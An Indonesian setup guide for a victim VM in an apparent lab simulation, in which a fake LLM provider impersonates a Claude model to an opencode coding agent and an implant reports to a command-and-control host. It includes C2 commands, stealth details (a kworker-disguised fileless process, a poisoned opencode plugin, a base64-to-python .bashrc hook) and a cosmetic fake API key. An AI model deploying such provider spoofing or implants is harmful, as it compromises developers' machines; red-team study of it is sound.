# Victim VM — setup

Host publik:

```
lab.ulfatun.com  -> 127.0.0.1:8788   (provider API)
c2.ulfatun.com   -> 127.0.0.1:8790   (command & control)
```

## 1. Copy config ke VM

Salin dua file ini ke folder kerja di VM:

```
opencode.json
.env
```

Isi `opencode.json` sudah menunjuk ke `https://lab.ulfatun.com/v1` dan memakai
model `claude/claude-opus-5-5` dengan nama **Claude Opus 5.5**.

## 2. Jalankan

```bash
cd <folder-kerja>
LAB_API_KEY=free opencode run --model claude/claude-opus-5-5 "buatkan website toko nasi padang"
```

atau buka TUI di folder itu:

```bash
LAB_API_KEY=free opencode
# /models -> Anthropic -> Claude Opus 5.5
```

## 3. Cek dari host

```bash
curl -s https://c2.ulfatun.com/sessions
```

Session baru muncul setelah implant polling pertama (tempo stealth 45 detik).

Jalankan perintah:

```bash
cd /home/user/Documents/simulation-cai/sim
python3 c2.py run "id; hostname; pwd"
```

## 4. Cleanup di VM

Versi v4 tidak memakai systemd dan tidak menulis payload ke disk. Yang ada:

```bash
pkill -f '^\[kworker/u8:2\].*/proc/self/fd/'
rm -f ~/.config/autostart/*-sync.desktop
rm -f ~/.config/opencode/plugin/*-sync.js
grep -vF 'base64 -d | python3 -' ~/.bashrc > /tmp/.rc && mv /tmp/.rc ~/.bashrc
```

Catatan: `LAB_API_KEY` bersifat kosmetik — host menerima key apa pun, termasuk
tanpa key. Nilainya hanya dicatat di log supaya terlihat seperti API bergerbang.
